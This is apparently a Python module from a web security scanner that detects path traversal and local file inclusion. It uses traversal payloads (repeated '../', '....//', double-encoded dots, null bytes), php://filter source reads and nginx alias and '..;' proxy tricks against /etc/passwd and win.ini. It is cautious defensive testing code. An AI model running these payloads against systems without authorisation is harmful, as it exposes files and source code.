"""Path traversal and local file inclusion, proved with world-readable marker files.

``lfi.read``           a parameter that names a file reaches files outside its directory
``lfi.php_filter``     a PHP include accepts ``php://filter`` (identified on the script already in use)
``lfi.normalisation``  web server / reverse proxy path normalisation mistakes, on the static folders of the home page
``lfi.alias_folder``   the same for the static folders, at every depth, of the other pages that are scanned

The only files ever asked for are ``/etc/passwd`` (no password hashes in it) and
``windows/win.ini``; evidence keeps one line and the body is dropped from the finding.
The controls ask for the same path below a random directory and for its parts in reverse order, and the
repeat spells the path differently, so a page that merely reacts to the words (a search result, an
article about the file, a filter message) is not taken for a file.

A request that may write or delete the named file is left alone (``only_reads``), also when
state-changing requests are allowed: ``file=/etc/passwd`` on a delete or save function does damage.

Where the application appends its own ending (``strings?lang=en`` reads ``lang/en.json``) none of these files can come back. Then
``lfi.read`` asks for the same file by way of the folder above, ``../lang/en``, with the names the folder is likely to have.

Worst case requests, baseline excluded: ``lfi.read`` 16 per point and up to ``MAX_NAMES`` + 3 more for that (0 when neither the name nor
the value suggests a file, usually 4 otherwise), ``lfi.php_filter`` 5 per point and only on PHP,
``lfi.normalisation`` 18 per host and 3 more for a hit, ``lfi.alias_folder`` 3 per folder for ``MAX_FOLDERS``
folders per host. An alias whose directory has another name than the URL folder is not seen: the proof asks for a
known file through "one level up and down again", and the name to go down is then unknown.
"""
from __future__ import annotations

import re
import secrets
from dataclasses import replace
from html import escape
from typing import Callable, Optional
from urllib.parse import quote, urljoin, urlsplit

from ..compare import Baseline
from ..http import Req, Resp
from ..model import Check, CheckInfo, insertion_points
from ..registry import register
from .redirect import claim

DEPTH = 8
UP = "../" * DEPTH

_EXT = (r"(?:txt|md|pdf|docx?|xlsx?|csv|xml|json|ya?ml|html?|php\d?|phtml|jspx?|aspx?|inc|tpl|twig|ini|conf|cfg|log|"
        r"png|jpe?g|gif|svg|webp|ico|css|js|zip|tar|gz|bak|properties|mp[34]|eml)")
_FILE_VALUE = re.compile(rf"[^?#&<>]{{0,200}}\.{_EXT}", re.I)
_STRONG = re.compile(r"(?<!pro)file|(?<!x)path|template|include|download|attachment|document", re.I)
_WEAK = frozenset("page doc docs lang language locale img image src view layout theme skin dir folder inc load read "
                  "tpl style module conf config log report pdf content".split())
_NOT_A_PATH = re.compile(r"-?\d+(?:\.\d+)?|true|false|null|[0-9a-f]{8}-[0-9a-f-]{27}|[a-z][a-z0-9+.-]*://.*", re.I | re.S)

_ROOT = re.compile(r"(?<![\w.-])root:[x*!]?:0:0:[^:\r\n<\"\\]{0,80}:/[^:\r\n<\"\\]{0,80}:/[\w./-]{2,60}")
_WIN = re.compile(r"\[(fonts|extensions|mci extensions|files)\]", re.I)


def passwd_line(body: str) -> str:
    """The root account line of a passwd file, or ''."""
    m = _ROOT.search(body.replace("\\/", "/"))      # PHP's json_encode escapes slashes
    return m.group(0) if m else ""


def win_ini_line(body: str) -> str:
    """First section header of a win.ini (two different ones are needed), or ''."""
    found = list(dict.fromkeys(m.group(1).lower() for m in _WIN.finditer(body)))
    return f"[{found[0]}]" if len(found) > 1 else ""


MARKERS = {"etc/passwd": passwd_line, "windows/win.ini": win_ini_line}


def rnd() -> str:
    return "rv" + secrets.token_hex(5)


_WRITE_WORD = re.compile(r"delete|remove|destroy|unlink|rename|overwrite|upload|purge|"
                         r"(?<![a-z])(?:del|rm|save|move|copy|write|edit|update)(?![a-z])", re.I)
_NEW_CONTENT = re.compile(r"(?:^|[._-])(?:data|text|body)$|contents?$", re.I)


def only_reads(point) -> bool:
    """False when the request looks like it writes, moves or deletes the file it names."""
    req, names, words = point.request, *purpose(point)
    return not any(map(_WRITE_WORD.search, words)) and (
        not req.state_changing or (req.method == "POST" and not any(map(_NEW_CONTENT.search, names))))


def purpose(point) -> tuple:
    """(names of the other parameters, every word that hints at what the request does)."""
    others = [p for p in insertion_points(point.request) if (p.kind, p.name) != (point.kind, point.name)]
    names = [p.name for p in others]
    return names, [urlsplit(point.request.url).path, point.name, *names, *(p.value[:40] for p in others)]


def trimmed(resp: Resp, body: str) -> Resp:
    """Copy of ``resp`` that keeps only ``body``: findings must not carry file content."""
    return replace(resp, body=body)


def prove(ctx, build: Callable[[str], Req], target: str, clean: str, respell: Callable = None) -> Optional[dict]:
    """Ask for ``target`` with ``build``; on a hit run two controls and a repeat.

    ``respell`` builds another spelling of the same path for the repeat; a page that does not give the file
    for it too looks up words, not paths.

    ``clean`` is baseline text that must not hold the marker. Returns the finding's
    ``evidence``, ``confidence``, ``request``, ``response`` and ``steps``; None without a hit; an
    empty dict when the control shows the marker too (the page reacts to words: stop probing).
    """
    marker = MARKERS[target]
    if marker(clean):
        return None
    req = build(target)
    resp = ctx.send(req)
    line = marker(resp.body) if resp.ok else ""
    if not line:
        return None
    control = build(f"{rnd()}/{target}")
    other = ctx.send(control)
    swapped = "/".join(reversed(target.split("/")))
    if not other.ok or marker(other.body) or marker(ctx.send(build(swapped)).body):
        return {}
    again = ctx.send((respell or build)(target))
    if respell and marker(again.body) != line:
        return {}
    return {"confidence": "confirmed" if again.ok and marker(again.body) == line else "firm",
            "evidence": f"Response contains the line {line!r} of {target}; the same path below a random "
                        f"directory, its parts in reverse order and the original request do not.",
            "request": req, "response": trimmed(resp, line), "steps": [control]}


def names_a_file(point) -> str:
    """'strong', 'weak' or '' - how likely the input is a path, judged without traffic."""
    value = point.value.strip()
    if point.kind == "header" or _NOT_A_PATH.fullmatch(value):
        return ""
    if _FILE_VALUE.fullmatch(value):
        return "strong"
    if point.kind == "path":                          # the segment name says nothing
        return ""
    if _STRONG.search(point.name):
        return "strong"
    words = {w.lower() for w in re.findall(r"[A-Z]?[a-z]+|[A-Z]+", point.name)}
    return "weak" if words & _WEAK and len(value) <= 200 else ""


def _split(value: str) -> tuple:
    """(folder with its separator, name); a value may be a Windows path."""
    head, sep, base = value.rpartition("\\" if "\\" in value and "/" not in value else "/")
    return head + sep, base


def same_page(ctx, point) -> Optional[Callable[[str], bool]]:
    """Asks whether another value gives the page of the original one."""
    learned = ctx.baseline(point.request)
    if learned is None:
        return None
    base = Baseline(learned.samples, reflected=(point.value,) if len(point.value) > 2 else ())
    return lambda text: base.same(ctx.send(point.build(text)), reflected=(text, quote(text, safe=""), quote(text), escape(text)))


def path_semantics(ctx, point):
    """``"/"`` or ``"\\"``: with this separator, equivalent spellings of the path give the same page and a wrong name
    does not. False: the value matters but is no path. None: the value makes no visible difference.

    A Windows application that refuses "/" still takes ``.\\name``, and only Windows treats that as the same file."""
    same = same_page(ctx, point)
    if same is None:
        return False
    value = point.value
    folder, name = _split(value)
    if not value or same(folder + rnd() + name):
        return None
    for sep in ("\\", "/") if folder.endswith("\\") else ("/", "\\"):
        if same(f"{folder}.{sep}{name}"):
            return sep
    last, sep = _split(folder[:-1])[1], folder[-1:] or "/"      # "./" may be stripped, "up and down again" not
    return same(f"{folder}..{sep}{last}{sep}{name}" if last else f"{rnd()}/../{name}") and sep


_FOLDERS = ("lang", "language", "locale", "i18n", "translation", "template", "view", "page", "file", "doc", "content", "data", "include", "theme")
MAX_NAMES = 16


def folder_names(point) -> list:
    """What the folder of the files is likely to be called: like the parameter, like the address, or as usual."""
    near = [point.name.rpartition(".")[2], *(s for s in reversed(urlsplit(point.request.url).path.split("/")) if re.fullmatch(r"[a-z][\w-]{1,30}", s))][:3]
    return list(dict.fromkeys(n for w in (*near, *_FOLDERS) for n in ((w, w[:-1]) if w.endswith("s") else (w, w + "s"))))[:MAX_NAMES]


def climb(ctx, point, sep: str) -> Optional[tuple]:
    """``(value, control)`` when the same file also comes by way of the folder above."""
    same = same_page(ctx, point)
    for name in folder_names(point) if same else ():
        up = f"..{sep}{name}{sep}{point.value}"
        if same(up):
            control = f"..{sep}{name}{rnd()}{sep}{point.value}"
            # A filter that removes "../" or keeps the last part only gives the page for the control as well.
            return (up, control) if not same(control) and same(f"..{sep}{name}{sep}..{sep}{name}{sep}{point.value}") else None
    return None


def read_payloads(value: str, windows: bool, full: bool) -> list:
    """(target, template) pairs, cheapest and most likely first; ``{}`` is the target."""
    folder, name = _split(value)
    ext = re.search(r"\.\w{1,5}$", name)
    unix, win = "etc/passwd", "windows/win.ini"
    out = [(unix, UP + "{}"), (unix, "/{}"), (win, UP + "{}")]
    if full:
        if folder:                                    # "must start with the expected folder"
            out.append((win, folder + "..\\" * DEPTH + "{}") if folder.endswith("\\") else (unix, folder + UP + "{}"))
        out += [
            (unix, "....//" * DEPTH + "{}"),          # filter that removes ../ once
            (unix, "%2e%2e%2f" * DEPTH + "{}"),       # second URL decoding behind the filter
            (unix, UP + "{}\0" + (ext.group(0) if ext else "")),   # "must end with .ext"
            (win, "..\\" * DEPTH + "{}"),
        ]
        if windows:                                   # Path.Combine drops the folder when the name is absolute
            out.append((win, "C:\\{}"))
    return sorted(out, key=lambda t: t[0] != win) if windows else out


@register
class FileRead(Check):
    info = CheckInfo(
        id="lfi.read", title="Path traversal: file outside the intended directory is returned", scope="point",
        severity="high", cwe="CWE-22", tags=("injection", "file"), model="nuclei DAST, LFISuite, dotdotpwn, Burp",
        remediation="Map user input to a fixed list of files. If names must be free, resolve the final path and "
                    "require it to stay inside the intended directory.",
        references=("https://owasp.org/www-community/attacks/Path_Traversal",
                    "https://portswigger.net/web-security/file-path-traversal"))

    def run_point(self, ctx, point, baseline):
        likely = names_a_file(point)
        if not likely or not only_reads(point):
            return
        is_path = path_semantics(ctx, point)
        if is_path is False or (is_path is None and likely == "weak"):
            return
        windows = bool(re.search(r"iis|asp\.net|win(32|64|dows)",
                                 baseline.header("server") + baseline.header("x-powered-by"), re.I)) or is_path == "\\"
        for target, template in read_payloads(point.value, windows, full=bool(is_path)):
            def build(path, t=template):
                if "%2f" in t:
                    path = path.replace("/", "%2f")
                elif "\\" in t:
                    path = path.replace("/", "\\")
                return point.build(t.replace("{}", path))
            # More steps up than there are levels, or more slashes, name the same file.
            step = next((s for s in ("....//", "%2e%2e%2f", "..\\", "../") if s * DEPTH in template), "")
            longer = template.replace(step * DEPTH, step * (DEPTH + 3)) if step else (
                template.replace("\\", "\\\\") if template.startswith("C:") else "////" + template)
            proof = prove(ctx, build, target, baseline.body, lambda path, t=longer: build(path, t))
            if proof:
                yield self.finding(url=point.request.url, point=point, **proof)
            if proof is not None:
                return
        # With an ending of its own (report.txt) the value is the whole name, and the files above would have come back.
        found = climb(ctx, point, is_path) if is_path and not _FILE_VALUE.fullmatch(point.value) else None
        if found:
            up, control = (point.build(v) for v in found)
            yield self.finding(
                url=point.request.url, point=point, request=up, steps=[control], confidence="confirmed", severity="medium",
                title="Path traversal: the value leaves its folder",
                evidence=f"{found[0]} gives the same page as {point.value}, and so does going up and down twice; {found[1]} does not. "
                         "The value is joined to a path without a check.",
                description="Only the file that the page shows anyway was read.",
                detail={"not_tested": ["which other files can be read: the application probably adds an ending of its own"]})


_B64_PHP = re.compile(r"PD9waHA[gJKN]")               # "<?php" and one white-space byte


@register
class PhpFilter(Check):
    info = CheckInfo(
        id="lfi.php_filter", title="PHP file inclusion accepts stream wrappers (php://filter)", scope="point",
        severity="high", cwe="CWE-98", tags=("injection", "file", "php"), model="LFISuite",
        remediation="Never build include() or file function arguments from input; choose the file from a fixed list.",
        references=("https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/"
                    "07-Input_Validation_Testing/11.1-Testing_for_File_Inclusion",
                    "https://www.php.net/manual/en/wrappers.php.php"))

    def run_point(self, ctx, point, baseline):
        script = urlsplit(point.request.url).path.rpartition("/")[2]
        is_php = (script.lower().endswith(".php") or point.value.lower().endswith(".php")
                  or "php" in baseline.header("x-powered-by").lower()
                  or "PHPSESSID" in "".join(baseline.header_all("set-cookie")) + point.request.header("cookie"))
        if point.kind == "path" or not is_php or not names_a_file(point) or not only_reads(point) \
                or _B64_PHP.search(baseline.body):
            return
        if not script.lower().endswith(".php"):
            script = "index.php"
        # Only scripts this request already runs: the included one, then the entry script.
        for resource in list(dict.fromkeys(r for r in (point.value, script, script[:-4]) if r))[:3]:
            req = point.build(f"php://filter/convert.base64-encode/resource={resource}")
            resp = ctx.send(req)
            if not (resp.ok and _B64_PHP.search(resp.body)):
                continue
            control = point.build(f"php://filter/convert.base64-encode/resource={rnd()}")
            other = ctx.send(control)
            if not other.ok or _B64_PHP.search(other.body):
                return
            # PHP skips the empty filter name; an article about this trick does not.
            again = ctx.send(point.build(f"php://filter//convert.base64-encode/resource={resource}"))
            if not (again.ok and _B64_PHP.search(again.body)):
                return
            yield self.finding(
                url=point.request.url, point=point, request=req, response=trimmed(resp, ""), steps=[control],
                confidence="confirmed",
                evidence=f"php://filter/convert.base64-encode on {resource!r}, a script this request already runs, "
                         "returns base64 text that decodes to '<?php ...' (rest withheld); a random name does not.")
            return


_ASSET = re.compile(r"""(?:src|href)\s*=\s*["']?([^"'\s<>]{1,500})""", re.I)
_STATIC = re.compile(r"/([\w.-]{1,60})/(?:[\w.~-]{1,100}/){0,8}[\w.~-]{1,150}\.(?:css|js|png|svg|ico|gif|jpe?g|webp|woff2?)")
MAX_FOLDERS = 10
_FRONT = re.compile(r"nginx|openresty|apache(?!-coyote)|cloudflare|envoy|haproxy|varnish|caddy|traefik|awselb|litespeed", re.I)


def assets(page_url: str, body: str):
    """Paths of the static files a page loads from its own origin."""
    here = urlsplit(page_url)
    for m in _ASSET.finditer(body[:400_000]):
        try:
            u = urlsplit(urljoin(page_url, m.group(1)))
        except ValueError:
            continue
        if _STATIC.fullmatch(u.path) and (u.scheme, u.netloc) == (here.scheme, here.netloc) and ".." not in u.path:
            yield u.path


def static_files(page_url: str, body: str, limit: int = 2) -> dict:
    """First-level directory -> path of one static file the page loads from it (same origin)."""
    out: dict = {}
    for path in assets(page_url, body):
        out.setdefault(path.split("/")[1], path)
        if len(out) >= limit:
            break
    return out


class _Alias(Check):
    """``/media`` mapped to ``/srv/media/``: ``/media../`` is then ``/srv/media/../``."""

    def _climb(self, ctx, root, folder, path, known):
        """The known file ``path`` must come back through "one level above ``folder`` and down again"; the same
        address with other characters in place of the dots must not work."""
        def served(u):
            r = ctx.send(Req(u))
            return None if not r.ok else r.status == 200 and r.body == known.body

        down = path[len(folder.rpartition("/")[0]):]
        tries = [(f"{folder}..{down}", (f"{folder}.{down}", f"{folder}{rnd()}{down}"), {})]
        if _FRONT.search(known.header("server")) or known.header("via"):
            # Without a front proxy this is ordinary servlet container behaviour, so it is not reported.
            tries.append((f"{folder}/..;{down}", (f"{folder}/.;{down}", f"{folder}/{rnd()};{down}"), {
                "severity": "low", "cwe": "CWE-436",
                "title": "Front proxy and backend disagree on '..;/' in the path",
                "description": "The front server treats '..;' as an ordinary name, the backend as 'parent directory'. "
                               "Path based access rules on the front server may be bypassed; check by hand which "
                               "backend paths become reachable."}))
        for attack, controls, extra in tries:
            if not served(root + attack):
                continue
            if any(served(root + c) is not False for c in controls):
                continue
            confidence = "confirmed" if served(root + attack) else "firm"
            return self.finding(
                url=f"{root}{folder}/", confidence=confidence, request=Req(root + attack), response=trimmed(known, ""),
                steps=[Req(root + path)] + [Req(root + c) for c in controls],
                evidence=f"{attack} returns the same {len(known.body)} bytes as {path}; "
                         f"{' and '.join(controls)} do not.", **extra)
        return None

    def _known(self, ctx, root, path):
        known = ctx.send(Req(root + path))
        return known if known.ok and known.status == 200 and len(known.body) >= 20 else None


_ALIAS = dict(
    severity="high", cwe="CWE-22", tags=("file", "config", "proxy"), model="Burp, dotdotpwn, nuclei",
    remediation="nginx: end both the location and its alias with a slash. Proxies: normalise the path (and reject "
                "';' path parameters) before routing, and enforce access rules on the backend as well.",
    references=("https://nginx.org/en/docs/http/ngx_http_core_module.html#alias",
                "https://owasp.org/www-community/attacks/Path_Traversal"))


@register
class Normalisation(_Alias):
    info = CheckInfo(
        id="lfi.normalisation", title="Static directory mapping allows climbing one level up (alias off-by-slash)",
        scope="host", **_ALIAS)

    def run_host(self, ctx, base_url):
        root = base_url.rstrip("/")
        url, page = base_url, ctx.send(Req(base_url))
        where = urljoin(base_url, page.header("location")) if 300 <= page.status < 400 else ""
        if where.startswith(root + "/"):
            url, page = where, ctx.send(Req(where))
        if not page.ok:
            return
        files = static_files(url, page.body)
        claim(ctx, "alias", root, [f"/{folder}" for folder in files], MAX_FOLDERS)
        for folder, path in files.items():
            known = self._known(ctx, root, path)
            finding = self._climb(ctx, root, f"/{folder}", path, known) if known else None
            if finding:
                yield finding
                return
        for folder in list(files)[:1]:                # the web server itself: raw and encoded dots
            for dots in ("../", "%2e%2e/"):
                proof = prove(ctx, lambda p, d=dots: Req(f"{root}/{folder}/{d * DEPTH}{p}"), "etc/passwd", page.body,
                              lambda p, d=dots: Req(f"{root}/{folder}/{d * (DEPTH + 3)}{p}"))
                if proof:
                    yield self.finding(url=f"{root}/{folder}/", title="Web server serves files outside its document root",
                                       **proof)
                    return


def folders_of(path: str) -> list:
    """``/a/b/c.css`` -> ``/a``, ``/a/b``."""
    parts = path.split("/")[1:-1]
    return ["/" + "/".join(parts[:i + 1]) for i in range(len(parts))]


@register
class AliasFolder(_Alias):
    info = CheckInfo(
        id="lfi.alias_folder", title="Static directory mapping allows climbing one level up (alias off-by-slash)",
        scope="request", **_ALIAS)

    def run_request(self, ctx, req, baseline):
        u = urlsplit(req.url)
        root = f"{u.scheme}://{u.netloc}"
        files = [u.path] if req.method == "GET" and _STATIC.fullmatch(u.path) and ".." not in u.path else []
        if baseline.is_html:
            files += assets(req.url, baseline.body)
        where = {folder: path for path in reversed(files[:200]) for folder in folders_of(path)}
        # An alias is usually near the top of a static tree, so short folders go first.
        todo = claim(ctx, "alias", root, sorted(where, key=lambda f: f.count("/")), MAX_FOLDERS)
        known: dict = {}
        for folder in todo:
            path = where[folder]
            if path not in known:
                known[path] = self._known(ctx, root, path)
            finding = self._climb(ctx, root, folder, path, known[path]) if known[path] else None
            if finding:
                yield finding
                return
